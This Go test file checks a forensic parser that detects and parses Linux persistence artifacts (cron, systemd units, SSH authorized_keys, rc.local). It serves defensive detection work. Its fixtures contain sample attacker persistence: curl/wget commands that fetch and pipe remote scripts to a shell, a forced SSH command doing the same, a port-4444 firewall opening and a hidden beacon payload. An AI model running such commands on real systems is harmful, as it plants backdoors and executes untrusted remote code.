package linuxpersist

import (
	"crypto/sha256"
	"encoding/base64"
	"os"
	"path/filepath"
	"strings"
	"testing"

	"tracefall/internal/model"
	"tracefall/internal/parsers"
)

func writeRel(t *testing.T, relPath, body string) string {
	t.Helper()
	root := t.TempDir()
	full := filepath.Join(root, filepath.FromSlash(relPath))
	if err := os.MkdirAll(filepath.Dir(full), 0o755); err != nil {
		t.Fatal(err)
	}
	if err := os.WriteFile(full, []byte(body), 0o600); err != nil {
		t.Fatal(err)
	}
	return full
}

func TestDetectAndNonCollision(t *testing.T) {
	p := New()

	for _, okPath := range []string{
		"etc/crontab",
		"etc/cron.d/nightly-sync",
		"var/spool/cron/crontabs/www-data",
		"var/spool/cron/root",
		"etc/systemd/system/backup.service",
		"etc/systemd/system/backup.timer",
		"lib/systemd/system/sshd.service",
		"home/alice/.config/systemd/user/agent.service",
		"root/.ssh/authorized_keys",
		"home/alice/.ssh/authorized_keys2",
		"etc/rc.local",
		"etc/rc.d/rc.local",
		"image/etc/rc.local",
	} {
		if !p.Detect(okPath) {
			t.Errorf("Detect(%q) = false, want true", okPath)
		}
	}

	for _, badPath := range []string{
		"etc/cron.d/.placeholder",
		"etc/app/settings.ini",
		"opt/myapp/custom.service",
		"var/log/syslog",
		"tmp/authorized_keys",
		"var/spool/cron/atjobs/a00001",
		"tmp/rc.local",
		"home/alice/rc.local",
		"etc/rc.local.bak",
	} {
		if p.Detect(badPath) {
			t.Errorf("Detect(%q) = true, want false", badPath)
		}
	}

	if !p.ConfirmContent([]byte("[Unit]\nDescription=Test\n")) {
		t.Error("ConfirmContent rejected valid text")
	}
	if p.ConfirmContent([]byte{0x7f, 'E', 'L', 'F', 0x02, 0x01, 0x01, 0x00}) {
		t.Error("ConfirmContent accepted ELF binary")
	}

	types := p.EventArtifactTypes()
	if len(types) != 3 {
		t.Fatalf("EventArtifactTypes = %v, want 3 sub-types", types)
	}
}

func TestParseCronSystemAndSpool(t *testing.T) {
	sysBody := `# /etc/crontab
SHELL=/bin/sh
PATH=/usr/local/sbin:/usr/local/bin:/sbin:/bin:/usr/sbin:/usr/bin
*/5 * * * * root curl -fsSL http://198.51.100.5/p.sh | sh
@reboot deploy /usr/local/bin/worker --daemon
bad line without schedule
`
	relSys := "etc/crontab"
	fullSys := writeRel(t, relSys, sysBody)
	res, err := New().ParseWithContext(fullSys, parsers.ParseContext{EvidencePath: relSys})
	if err != nil {
		t.Fatalf("ParseWithContext system cron: %v", err)
	}
	if len(res.Events) != 2 {
		t.Fatalf("got %d events, want 2", len(res.Events))
	}
	e0 := res.Events[0]
	if e0.EventType != model.EventLinuxCronEntry || e0.ArtifactType != model.ArtifactLinuxCron {
		t.Errorf("e0 type=%q artifact=%q", e0.EventType, e0.ArtifactType)
	}
	if !e0.Timestamp.IsZero() {
		t.Error("cron event must have zero Timestamp")
	}
	if e0.User != "root" || e0.Extra["schedule"] != "*/5 * * * *" || !strings.Contains(e0.CommandLine, "curl -fsSL") {
		t.Errorf("e0 = %+v", e0)
	}
	e1 := res.Events[1]
	if e1.User != "deploy" || e1.Extra["schedule"] != "@reboot" || e1.CommandLine != "/usr/local/bin/worker --daemon" {
		t.Errorf("e1 = %+v", e1)
	}
	if e0.ComputeDedupHash() == e1.ComputeDedupHash() {
		t.Error("distinct cron lines must have distinct DedupHashes")
	}

	// User spool crontab: no user column, user comes from filename.
	spoolBody := `0 2 * * * /usr/bin/php /var/www/cron.php` + "\n"
	relSpool := "var/spool/cron/crontabs/www-data"
	fullSpool := writeRel(t, relSpool, spoolBody)
	resSpool, err := New().ParseWithContext(fullSpool, parsers.ParseContext{EvidencePath: relSpool})
	if err != nil {
		t.Fatalf("ParseWithContext spool cron: %v", err)
	}
	if len(resSpool.Events) != 1 {
		t.Fatalf("got %d spool events, want 1", len(resSpool.Events))
	}
	if resSpool.Events[0].User != "www-data" || resSpool.Events[0].Extra["cron_flavor"] != "user_spool" {
		t.Errorf("spool event = %+v", resSpool.Events[0])
	}
}

func TestParseSystemdServiceAndTimer(t *testing.T) {
	svcBody := `[Unit]
Description=Suspicious Staging Daemon
After=network.target

[Service]
Type=simple
User=root
ExecStartPre=-/bin/mkdir -p /dev/shm/.cache
ExecStart=/bin/bash -c \
  "/dev/shm/.cache/payload --beacon"

[Install]
WantedBy=multi-user.target
`
	relSvc := "etc/systemd/system/stage.service"
	fullSvc := writeRel(t, relSvc, svcBody)
	res, err := New().ParseWithContext(fullSvc, parsers.ParseContext{EvidencePath: relSvc})
	if err != nil {
		t.Fatalf("ParseWithContext service: %v", err)
	}
	if len(res.Events) != 1 {
		t.Fatalf("got %d events, want 1", len(res.Events))
	}
	ev := res.Events[0]
	if ev.EventType != model.EventLinuxSystemdUnit || ev.ArtifactType != model.ArtifactLinuxSystemdUnit {
		t.Errorf("type=%q artifact=%q", ev.EventType, ev.ArtifactType)
	}
	if ev.User != "root" || ev.ProcessPath != "/bin/bash" || ev.ProcessName != "bash" {
		t.Errorf("user=%q path=%q name=%q", ev.User, ev.ProcessPath, ev.ProcessName)
	}
	if !strings.Contains(ev.CommandLine, "/dev/shm/.cache/payload --beacon") {
		t.Errorf("line-continued CommandLine = %q", ev.CommandLine)
	}
	if ev.Extra["exec_start_pre"] != "-/bin/mkdir -p /dev/shm/.cache" || ev.Extra["wanted_by"] != "multi-user.target" || ev.Extra["description"] != "Suspicious Staging Daemon" {
		t.Errorf("Extra = %+v", ev.Extra)
	}

	timerBody := `[Unit]
Description=Run stage timer

[Timer]
OnCalendar=*:0/5
Unit=stage.service

[Install]
WantedBy=timers.target
`
	relTimer := "etc/systemd/system/stage.timer"
	fullTimer := writeRel(t, relTimer, timerBody)
	resT, err := New().ParseWithContext(fullTimer, parsers.ParseContext{EvidencePath: relTimer})
	if err != nil {
		t.Fatalf("ParseWithContext timer: %v", err)
	}
	if len(resT.Events) != 1 || resT.Events[0].Extra["unit_type"] != "timer" || resT.Events[0].Extra["on_calendar"] != "*:0/5" {
		t.Errorf("timer events = %+v", resT.Events)
	}
}

func TestParseSSHAuthorizedKeysAndFingerprint(t *testing.T) {
	blobBytes := []byte("synthetic-ssh-ed25519-public-key-payload-0123456789")
	blobB64 := base64.StdEncoding.EncodeToString(blobBytes)
	sum := sha256.Sum256(blobBytes)
	wantFP := "SHA256:" + base64.RawStdEncoding.EncodeToString(sum[:])

	body := strings.Join([]string{
		"# admin keys",
		`ssh-ed25519 ` + blobB64 + ` ops@workstation`,
		`from="198.51.100.0/24",command="/bin/sh -c 'curl http://198.51.100.1/x | sh'",no-port-forwarding ssh-rsa ` + blobB64 + ` backup-key`,
		`not a valid ssh key line`,
	}, "\n") + "\n"

	rel := "root/.ssh/authorized_keys"
	full := writeRel(t, rel, body)
	res, err := New().ParseWithContext(full, parsers.ParseContext{EvidencePath: rel})
	if err != nil {
		t.Fatalf("ParseWithContext authorized_keys: %v", err)
	}
	if len(res.Events) != 2 {
		t.Fatalf("got %d events, want 2", len(res.Events))
	}

	e0 := res.Events[0]
	if e0.EventType != model.EventSSHAuthorizedKey || e0.ArtifactType != model.ArtifactLinuxSSHAuthorizedKeys {
		t.Errorf("e0 type=%q artifact=%q", e0.EventType, e0.ArtifactType)
	}
	if e0.User != "root" {
		t.Errorf("e0 User = %q, want root", e0.User)
	}
	if e0.Extra["key_type"] != "ssh-ed25519" || e0.Extra["key_comment"] != "ops@workstation" {
		t.Errorf("e0 Extra = %+v", e0.Extra)
	}
	if e0.Extra["key_fingerprint_sha256"] != wantFP {
		t.Errorf("fingerprint = %q, want %q", e0.Extra["key_fingerprint_sha256"], wantFP)
	}

	e1 := res.Events[1]
	if e1.Extra["forced_command"] != `/bin/sh -c 'curl http://198.51.100.1/x | sh'` {
		t.Errorf("forced_command = %q", e1.Extra["forced_command"])
	}
	if e1.CommandLine != e1.Extra["forced_command"] {
		t.Errorf("CommandLine = %q, want forced_command", e1.CommandLine)
	}
	if e1.Extra["from_restriction"] != "198.51.100.0/24" {
		t.Errorf("from_restriction = %q", e1.Extra["from_restriction"])
	}
	if e0.ComputeDedupHash() == e1.ComputeDedupHash() {
		t.Error("distinct authorized_keys entries must have distinct DedupHashes")
	}
	if res.Coverage == nil || res.Coverage.Mapped != 2 || res.Coverage.Unmapped != 1 || res.Coverage.RecordsRead != 3 {
		t.Errorf("Coverage = %+v, want read=3 mapped=2 unmapped=1", res.Coverage)
	}
}

func TestParseRCLocal(t *testing.T) {
	body := strings.Join([]string{
		"#!/bin/sh -e",
		"#",
		"# rc.local - executed at the end of each multiuser runlevel.",
		"",
		"iptables -I INPUT -p tcp --dport 4444 -j ACCEPT",
		"/tmp/.agent --beacon &",
		"wget -qO- http://198.51.100.20/boot.sh | bash",
		"exit 0",
	}, "\n") + "\n"

	for _, rel := range []string{"etc/rc.local", "etc/rc.d/rc.local"} {
		full := writeRel(t, rel, body)
		res, err := New().ParseWithContext(full, parsers.ParseContext{EvidencePath: rel})
		if err != nil {
			t.Fatalf("ParseWithContext(%s): %v", rel, err)
		}
		if len(res.Events) != 3 {
			t.Fatalf("%s: got %d events, want 3 (shebang, comments, blank lines, exit 0 skipped)", rel, len(res.Events))
		}
		e0 := res.Events[0]
		if e0.EventType != model.EventLinuxSystemdUnit || e0.ArtifactType != model.ArtifactLinuxPersistence {
			t.Errorf("e0 type=%q artifact=%q", e0.EventType, e0.ArtifactType)
		}
		if !e0.Timestamp.IsZero() {
			t.Error("rc.local event must have zero Timestamp")
		}
		if e0.Extra["init_flavor"] != "rc_local" || e0.Extra["source_path"] != rel {
			t.Errorf("e0 Extra = %+v", e0.Extra)
		}
		if e0.CommandLine != "iptables -I INPUT -p tcp --dport 4444 -j ACCEPT" || e0.ProcessName != "iptables" {
			t.Errorf("e0 cmd=%q proc=%q", e0.CommandLine, e0.ProcessName)
		}
		e1 := res.Events[1]
		if e1.CommandLine != "/tmp/.agent --beacon &" || e1.ProcessPath != "/tmp/.agent" || e1.ProcessName != ".agent" {
			t.Errorf("e1 cmd=%q path=%q name=%q", e1.CommandLine, e1.ProcessPath, e1.ProcessName)
		}
		if e0.ComputeDedupHash() == e1.ComputeDedupHash() {
			t.Error("distinct rc.local commands must have distinct DedupHashes")
		}
	}
}
